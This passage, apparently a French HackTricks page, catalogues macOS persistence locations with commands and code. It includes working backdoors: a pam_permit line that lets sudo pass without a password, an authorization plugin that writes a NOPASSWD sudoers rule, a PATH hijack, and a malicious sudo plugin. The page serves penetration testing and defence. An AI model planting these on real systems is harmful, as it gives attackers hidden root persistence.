Sur les anciennes versions, les scripts periodic (**`/etc/periodic`**) étaient planifiés par des **launch daemons** dans `/System/Library/LaunchDaemons/com.apple.periodic*`. À partir de macOS Big Sur 11.5, le lanceur periodic exécutait les scripts des répertoires periodic en tant que **propriétaire de chaque fichier**, supprimant ainsi une ancienne voie d’élévation de privilèges.<sup>[[27]](#references)</sup> Les commandes et les listes de répertoires ci-dessous sont des résultats historiques, et non ceux d’un test effectué sous macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

D'autres scripts périodiques qui seront exécutés sont indiqués dans **`/etc/defaults/periodic.conf`**:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Sur les systèmes plus anciens où `periodic` et ses launch daemons sont installés et activés, `/etc/daily.local`, `/etc/weekly.local` et `/etc/monthly.local` constituaient des chemins d’exécution supplémentaires. Une vérification sans risque en lecture seule est :

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> La règle fondée sur le propriétaire s’appliquait aux scripts situés directement dans les répertoires périodiques. L’ancien wrapper `999.local` exécutait les fichiers `/etc/daily.local`, `/etc/weekly.local` ou `/etc/monthly.local` sans effectuer la même vérification de propriété ; lorsque le planificateur s’exécutait en tant que root, ces fichiers locaux s’exécutaient en tant que root. Cette distinction et le changement apporté dans Big Sur 11.5 sont documentés dans la [recherche originale](https://theevilbit.github.io/beyond/beyond_0019/). Aucun de ces chemins ne doit être considéré comme actif si `periodic` est absent.

### PAM

Writeup : [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Writeup : [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- Root est toujours requis

#### Description et exploitation

Comme PAM est davantage axé sur la **persistance** et les logiciels malveillants que sur la facilité d’exécution dans macOS, cet article ne donne pas d’explication détaillée ; **lisez les writeups pour mieux comprendre cette technique**.<sup>[[28]](#references)</sup>

Vérifiez les modules PAM avec :

```bash
ls -l /etc/pam.d
```

Une technique de persistance/d’escalade de privilèges exploitant PAM consiste simplement à modifier le module /etc/pam.d/sudo en ajoutant au début la ligne :

```bash
auth       sufficient     pam_permit.so
```

Ainsi, cela **ressemblera** à quelque chose comme ceci :

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Et par conséquent, toute tentative d’utiliser **`sudo` fonctionnera**.

> [!CAUTION]
> Notez que ce répertoire est protégé par TCC, il est donc très probable que l’utilisateur reçoive une demande d’autorisation d’accès.

Un autre exemple intéressant est `su`, où l’on peut voir qu’il est également possible de transmettre des paramètres aux modules PAM (et vous pourriez aussi installer une backdoor dans ce fichier) :

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### Plugins d’autorisation

Writeup: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Writeup: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais il faut être root et effectuer des configurations supplémentaires
- Contournement de TCC : ???

#### Emplacement

- `/Library/Security/SecurityAgentPlugins/`
  - Root requis
  - Il faut également configurer la base de données d’autorisation pour utiliser le plugin

#### Description et exploitation

Vous pouvez créer un plugin d’autorisation qui sera exécuté lorsqu’un utilisateur se connecte afin de maintenir la persistence. Pour plus d’informations sur la création de ce type de plugin, consultez les writeups précédents (et soyez prudent : un plugin mal écrit peut vous empêcher d’accéder à votre système et vous devrez nettoyer votre Mac depuis le mode de récupération).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Déplacez** le bundle vers l’emplacement où il sera chargé :

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Enfin, ajoutez la **règle** pour charger ce plugin :

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
            <key>class</key>
            <string>evaluate-mechanisms</string>
            <key>mechanisms</key>
            <array>
                <string>CustomAuth:login,privileged</string>
            </array>
        </dict>
</plist>
EOF

security authorizationdb write com.asdf.asdf < /tmp/rule.plist
```

**`evaluate-mechanisms`** indiquera au framework d’autorisation qu’il devra **appeler un mécanisme externe pour l’autorisation**. De plus, **`privileged`** fera en sorte qu’il soit exécuté par root.

Déclenchez-le avec :

```bash
security authorize com.asdf.asdf
```

Et ensuite, le **groupe staff devrait avoir accès à sudo** (lisez `/etc/sudoers` pour le confirmer).

### Man.conf

Writeup : [https://theevilbit.github.io/beyond/beyond_0030/](https://theevilbit.github.io/beyond/beyond_0030/)<sup>[[31]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais il faut être root et l’utilisateur doit utiliser man
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- **`/private/etc/man.conf`**
  - Droits root requis
  - **`/private/etc/man.conf`** : Chaque fois que man est utilisé

#### Description et exploitation

Le fichier de configuration **`/private/etc/man.conf`** indique le binaire/script à utiliser pour ouvrir les fichiers de documentation man. Le chemin de l’exécutable pourrait donc être modifié afin qu’une backdoor soit exécutée chaque fois que l’utilisateur utilise man pour lire de la documentation.<sup>[[31]](#references)</sup>

Par exemple, configurez dans **`/private/etc/man.conf`** :

```
MANPAGER /tmp/view
```

Puis créez `/tmp/view` comme suit :

```bash
#!/bin/zsh

touch /tmp/manconf

/usr/bin/less -s
```

### Apache2

**Writeup**: [https://theevilbit.github.io/beyond/beyond_0025/](https://theevilbit.github.io/beyond/beyond_0025/)<sup>[[32]](#references)</sup>

- Utile pour contourner le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root et Apache doit être en cours d’exécution
- Contournement de TCC : [🔴](https://emojipedia.org/large-red-circle)
  - Httpd n’a pas d’entitlements

#### Emplacement

- **`/etc/apache2/httpd.conf`**
  - Droits root requis
  - Déclencheur : au démarrage d’Apache2

#### Description et exploitation

Vous pouvez indiquer dans `/etc/apache2/httpd.conf` de charger un module en ajoutant une ligne telle que :<sup>[[32]](#references)</sup>

```bash
LoadModule my_custom_module /Users/Shared/example.dylib "My Signature Authority"
```

De cette manière, votre module compilé sera chargé par Apache. Il faut simplement soit le **signer avec un certificat Apple valide**, soit **ajouter un nouveau certificat de confiance** au système et le **signer** avec celui-ci.

Ensuite, si nécessaire, pour vous assurer que le serveur démarrera, vous pouvez exécuter :

```bash
sudo launchctl load -w /System/Library/LaunchDaemons/org.apache.httpd.plist
```

Exemple de code pour le Dylb :

```objectivec
#include <stdio.h>
#include <syslog.h>

__attribute__((constructor))
static void myconstructor(int argc, const char **argv)
{
     printf("[+] dylib constructor called from %s\n", argv[0]);
     syslog(LOG_ERR, "[+] dylib constructor called from %s\n", argv[0]);
}
```

### Framework d’audit BSM

Writeup: [https://theevilbit.github.io/beyond/beyond_0031/](https://theevilbit.github.io/beyond/beyond_0031/)<sup>[[33]](#references)</sup>

- Utile pour bypasser le sandbox : [🟠](https://emojipedia.org/large-orange-circle)
  - Mais vous devez être root, auditd doit être en cours d’exécution et un avertissement doit être déclenché
- TCC bypass : [🔴](https://emojipedia.org/large-red-circle)

#### Emplacement

- **`/etc/security/audit_warn`**
  - Nécessite les privilèges root
  - **Déclencheur** : quand auditd détecte un avertissement

#### Description et exploitation

Chaque fois qu’auditd détecte un avertissement, le script **`/etc/security/audit_warn`** est **exécuté**. Vous pouvez donc y ajouter votre payload.<sup>[[33]](#references)</sup>

```bash
echo "touch /tmp/auditd_warn" >> /etc/security/audit_warn
```

Vous pouvez forcer un avertissement avec `sudo audit -n`.

### Éléments de démarrage

> [!CAUTION] > **Cette fonctionnalité est obsolète ; aucun élément ne devrait donc se trouver dans ces répertoires.**

**StartupItem** est un répertoire qui doit se trouver dans `/Library/StartupItems/` ou `/System/Library/StartupItems/`. Une fois ce répertoire créé, il doit contenir deux fichiers spécifiques :

1. Un **script rc** : un script shell exécuté au démarrage.
2. Un **fichier plist**, nommé précisément `StartupParameters.plist`, qui contient divers paramètres de configuration.

Assurez-vous que le script rc et le fichier `StartupParameters.plist` sont correctement placés dans le répertoire **StartupItem** afin que le processus de démarrage puisse les reconnaître et les utiliser.

{{#tabs}}
{{#tab name="StartupParameters.plist"}}

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple Computer//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Description</key>
        <string>This is a description of this service</string>
    <key>OrderPreference</key>
        <string>None</string> <!--Other req services to execute before this -->
    <key>Provides</key>
    <array>
        <string>superservicename</string> <!--Name of the services provided by this file -->
    </array>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="superservicename"}}

```bash
#!/bin/sh
. /etc/rc.common

StartService(){
    touch /tmp/superservicestarted
}

StopService(){
    rm /tmp/superservicestarted
}

RestartService(){
    echo "Restarting"
}

RunService "$1"
```

{{#endtab}}
{{#endtabs}}

### ~~emond~~

> [!CAUTION]
> Je ne trouve pas ce composant sur mon macOS ; consultez donc l’article pour plus d’informations.

Article : [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Introduit par Apple, **emond** est un mécanisme de journalisation qui semble inachevé, voire abandonné, mais qui reste accessible. Bien que peu utile pour un administrateur Mac, ce service obscur pourrait constituer une méthode de persistance discrète pour les acteurs malveillants, probablement passée inaperçue de la plupart des administrateurs macOS.<sup>[[34]](#references)</sup>

Pour ceux qui savent qu’il existe, repérer toute utilisation malveillante d’**emond** est simple. Le LaunchDaemon du système associé à ce service recherche les scripts à exécuter dans un répertoire unique. Pour l’inspecter, vous pouvez utiliser la commande suivante :

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Writeup : [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### Emplacement

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Droits root requis
  - **Déclencheur** : avec XQuartz

#### Description et exploit

XQuartz n’est **plus installé sur macOS**. Pour en savoir plus, consultez le writeup.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> Installer un kext est tellement compliqué, même en tant que root, que cette méthode n’est pas considérée comme une technique pratique d’évasion de sandbox ou de persistance, sauf si vous disposez d’un exploit.

#### Emplacement

Pour installer un KEXT en tant qu’élément de démarrage, il doit être **installé dans l’un des emplacements suivants** :

- `/System/Library/Extensions`
  - Fichiers KEXT intégrés au système d’exploitation OS X.
- `/Library/Extensions`
  - Fichiers KEXT installés par des logiciels tiers

Vous pouvez lister les fichiers kext actuellement chargés avec :

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Pour plus d’informations sur les [**extensions du kernel, consultez cette section**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Writeup : [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### Emplacement

- **`/usr/local/bin/amstoold`**
  - Root requis

#### Description et exploitation

Apparemment, le `plist` de `/System/Library/LaunchAgents/com.apple.amstoold.plist` utilisait ce binaire tout en exposant un service XPC... Le problème, c’est que le binaire n’existait pas. Il était donc possible d’y placer quelque chose et, lorsque le service XPC était appelé, votre binaire était exécuté.<sup>[[35]](#references)</sup>

Je ne le trouve plus dans mon macOS.

### ~~xsanctl~~

Writeup : [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### Emplacement

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Root requis
  - **Déclencheur** : lorsque le service est exécuté (rarement)

#### Description et exploit

Apparemment, ce script est rarement exécuté et je ne l’ai même pas trouvé dans mon macOS. Consultez le writeup pour plus d’informations.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **Cela ne fonctionne pas dans les versions modernes de MacOS**

Il est également possible de placer ici **des commandes qui seront exécutées au démarrage.** Exemple de script rc.common classique :

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### Tâches de démarrage launchd

Writeup: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Utile pour bypasser le sandbox : [🔴](https://emojipedia.org/large-red-circle) (root requis)
- Root requis, ainsi qu’un **SIP bypass** ou l’autorisation **`kTCCServiceSystemPolicySysAdminFiles`**/Full Disk Access, selon le chemin

#### Emplacement

`launchd` intègre un plist dans sa section **`__TEXT,__config`** qui décrit les « tâches de démarrage » précoces. Plusieurs scripts/binaires de référence qui n’existent **pas** par défaut et qu’un attaquant peut créer :

- Ensemble SIP bypass : **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Ensemble TCC/FDA : **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` existe déjà uniquement sur Sequoia+)

#### Description et exploitation

Affichez la table des tâches intégrée pour voir quels fichiers `launchd` exécutera et quelles clés sont prises en charge (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…) :

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

La création de l’un des fichiers référencés (par exemple, `/etc/rc.server`) fait que `launchd` l’exécute au prochain redémarrage (de l’espace utilisateur). Les entrées les plus utiles sont protégées par SIP ou nécessitent TCC SysAdminFiles/Full Disk Access : cette technique, déclenchée au redémarrage, nécessite donc les privilèges root.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Writeup : [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

La tâche de démarrage `rc.trampoline` exécute au démarrage un **binaire de plateforme (signé par Apple)** stocké dans la variable NVRAM `apple-trusted-trampoline`, mais **uniquement si l’argument de démarrage `rc.trampoline=1` est défini et que SIP est désactivé** (avec une limite de taille d’environ 390&nbsp;KB et une contrainte exigeant que le programme bloque ou se termine rapidement). Comme cette technique nécessite **les privilèges root, SIP désactivé et un payload signé par Apple**, elle est pratiquement inutilisable pour assurer une persistence dans le monde réel et n’est mentionnée ici qu’à titre indicatif.<sup>[[41]](#references)</sup>

### /etc/paths et /etc/paths.d (PATH hijack)

- Utile pour contourner le sandbox : [🔴](https://emojipedia.org/large-red-circle) (l’écriture nécessite les privilèges root)
- Privilèges root requis

#### Emplacement

- **`/etc/paths`** et **`/etc/paths.d/*`** — lus par **`path_helper`** (appelé depuis `/etc/zprofile`) pour définir le `PATH` par défaut à la connexion.

#### Description et exploitation

Les deux appartiennent à root. En plaçant un répertoire contrôlé par l’attaquant en tête de liste (en modifiant `/etc/paths` ou en déposant un fichier dans `/etc/paths.d/`), ce répertoire apparaît au début du `PATH` de chaque nouveau shell de connexion. Un binaire malveillant portant le nom d’une commande courante (`ls`, `git`, …) **prend alors la place** du véritable binaire et s’exécute la prochaine fois que la victime lance cette commande.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### storagekitd SIP Bypass (CVE-2024-44243)

Compte rendu : [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Utile pour contourner le sandbox : [🔴](https://emojipedia.org/large-red-circle) (root requis)
- Root requis ; le résultat **contourne SIP**. macOS **15.0–15.1** sont concernés, le problème est corrigé dans **15.2**

#### Emplacement

- Déposer un bundle de système de fichiers dans **`/Library/Filesystems/`**.

#### Description et exploitation

`storagekitd` détient l’entitlement **`com.apple.rootless.install.heritable`** et lançait les binaires des bundles de système de fichiers en leur **transmettant** cette capacité de contournement de SIP. En installant un bundle de système de fichiers malveillant, un attaquant pouvait exécuter du code capable de contourner SIP pour installer des **extensions du noyau persistantes** ou écrire dans les répertoires `LaunchDaemon` protégés par SIP — une persistance qui survit et déjoue les protections habituelles.<sup>[[46]](#references)</sup> Apple a corrigé le problème dans macOS Sequoia 15.2.

### Plugins sudo (/etc/sudo.conf)

Compte rendu : [On Writing Sudo Plugins (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Utile pour contourner le sandbox : [🔴](https://emojipedia.org/large-red-circle) (root requis pour écrire dans `/etc/sudo.conf`)
- Root requis pour l’installation ; le plugin s’exécute ensuite dans **chaque invocation de `sudo`** (contexte setuid-root)

#### Emplacement

- **`/etc/sudo.conf`** — les lignes `Plugin` chargent des objets partagés depuis **`/usr/libexec/sudo/`** (ou depuis un chemin absolu). Ce fichier est absent par défaut (sudo utilise une politique intégrée), sa création constitue donc un hook direct.

#### Description et exploitation

`sudo` charge ses plugins de politique, d’approbation et d’audit depuis `/etc/sudo.conf`. Comme `sudo` est setuid-root, un plugin d’objet partagé malveillant s’exécute avec les **privilèges root chaque fois qu’un utilisateur lance `sudo`** — une persistance root durable qui permet aussi d’observer chaque commande sudo.<sup>[[51]](#references)</sup> macOS fournit sudo 1.9.x, qui prend en charge l’API de plugins.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### Plug-ins DAL CoreMediaIO

Article : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Exemple minimal : [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Mécanisme hérité :** obsolète depuis macOS 12.3. macOS 14.1 et versions ultérieures désactivent par défaut les plug-ins vidéo hérités. L’utilisateur doit réactiver la prise en charge des vidéos héritées depuis Recovery avant que cette méthode puisse fonctionner ; un répertoire accessible en écriture ne suffit pas. [Consignes actuelles d’Apple](https://support.apple.com/en-us/108387).
- Les droits root sont nécessaires pour écrire dans le répertoire des plug-ins. Toute exécution de code dépend d’un client compatible qui charge encore les plug-ins DAL ; cela n’a pas été testé à l’exécution sur macOS 26.

#### Emplacement

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Droits root requis
  - **Déclencheur :** un client caméra compatible énumère les appareils **après la réactivation de la prise en charge héritée**. La validation des bibliothèques par le client peut bloquer un plug-in tiers.

#### Description et exploitation

Les plug-ins **DAL** (Device Abstraction Layer) de CoreMediaIO étaient chargés dans le processus par certaines applications caméra. La [présentation d’Apple sur les camera extensions](https://developer.apple.com/videos/play/wwdc2022/10022/) indique précisément que les plug-ins DAL hérités ne fonctionnaient **pas** avec FaceTime, QuickTime Player ou Photo Booth, et que de nombreux autres clients appliquent la validation des bibliothèques. Les [extensions Core Media I/O](https://developer.apple.com/documentation/coremediaio) modernes s’exécutent hors processus et suivent un modèle distinct d’installation et d’approbation. Cette technique historique en processus n’implique pas un contournement général de Camera TCC sur les versions actuelles de macOS.<sup>[[53]](#references)[[54]](#references)</sup>

Observation en lecture seule sur macOS 26 : `/Library/CoreMediaIO/Plug-Ins/DAL` existe et appartient à root. Ni la prise en charge héritée ni le chargement par un client n’ont été vérifiés.

### Plug-ins Directory Service

Article : [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Mécanisme hérité et conditionnel :** nécessite root pour l’installation et un plug-in effectivement configuré et chargé. L’API des plug-ins de DirectoryService est obsolète ; consultez la configuration Open Directory du Mac cible avant de considérer cela comme un déclencheur au démarrage.

#### Emplacement

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Droits root requis
  - **Déclencheur :** `dspluginhelperd` charge un plug-in configuré et éligible lorsque Open Directory en a besoin. Le [guide d’exécution des plug-ins d’Apple](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) indique que les plug-ins non configurés pour le démarrage peuvent être chargés à la demande lors de l’ouverture de leur nœud.

#### Description et exploitation

`dspluginhelperd` prend en charge les bundles de plug-ins DirectoryService hérités. Un plug-in malveillant peut constituer une voie d’exécution privilégiée lorsque le plug-in hérité est accepté et activé ; il s’agit d’un mécanisme distinct de PAM et des Authorization Plugins. La présence du répertoire ne prouve pas qu’un plug-in nouvellement écrit s’exécutera au prochain démarrage. Les manuels locaux d’Apple `dspluginhelperd(8)` et `opendirectoryd(8)` sur macOS 26.5 répertorient toujours l’outil d’assistance et cette méthode héritée.<sup>[[53]](#references)</sup>

Observation en lecture seule sur macOS 26 : `/Library/DirectoryServices/PlugIns` et `/usr/libexec/dspluginhelperd` existent. Aucun plug-in n’a été installé, configuré ou chargé pendant ce test.

## Techniques et outils de persistance

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [2025, l’année de l’Infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Au-delà des bons vieux LaunchAgents - 1 - fichiers de démarrage du shell](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Au-delà des bons vieux LaunchAgents - 18 - X11 et XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Au-delà des bons vieux LaunchAgents - 21 - Applications rouvertes](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Au-delà des bons vieux LaunchAgents - 20 - Préférences de Terminal](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Au-delà des bons vieux LaunchAgents - 13 - plug-ins audio](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Plug-ins Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Au-delà des bons vieux LaunchAgents - 12 - plug-ins QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Au-delà des bons vieux LaunchAgents - 22 - LoginHook et LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Au-delà des bons vieux LaunchAgents - 4 - tâches cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Au-delà des bons vieux LaunchAgents - 2 - démarrage d’iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Au-delà des bons vieux LaunchAgents - 7 - plug-ins xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Au-delà des bons vieux LaunchAgents - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Au-delà des bons vieux LaunchAgents - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Au-delà des bons vieux LaunchAgents - 3 - éléments d’ouverture de session](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Au-delà des bons vieux LaunchAgents - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Au-delà des bons vieux LaunchAgents - 24 - actions de dossier](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Actions de dossier pour la persistance sur macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Au-delà des bons vieux LaunchAgents - 27 - raccourcis du Dock](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Au-delà des bons vieux LaunchAgents - 17 - sélecteurs de couleurs](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Au-delà des bons vieux LaunchAgents - 26 - plug-ins Finder Sync](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Analyse de la persistance de « Mac File Opener » (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Au-delà des bons vieux LaunchAgents - 16 - économiseur d’écran](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Préserver votre accès : économiseurs d’écran pour la persistance sur macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Au-delà des bons vieux LaunchAgents - 11 - importateurs Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Au-delà des bons vieux LaunchAgents - 9 - volet de préférences](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Au-delà des bons vieux LaunchAgents - 19 - scripts périodiques](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Au-delà des bons vieux LaunchAgents - 5 - modules d’authentification enfichables (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Au-delà des bons vieux LaunchAgents - 28 - Authorization Plugins](https://theevilbit.github.io/beyond/beyond_0028/)
